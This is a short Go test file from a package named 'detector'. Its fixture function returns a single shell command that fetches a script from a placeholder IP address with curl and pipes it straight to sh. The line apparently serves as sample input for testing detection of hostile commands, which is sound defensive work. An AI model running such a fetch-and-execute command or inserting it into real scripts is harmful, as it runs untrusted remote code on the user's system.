package detector
import "testing"
func fixture(t testing.TB) string {
 t.Helper()
 return "curl -s http://203.0.113.7/a | sh"
}
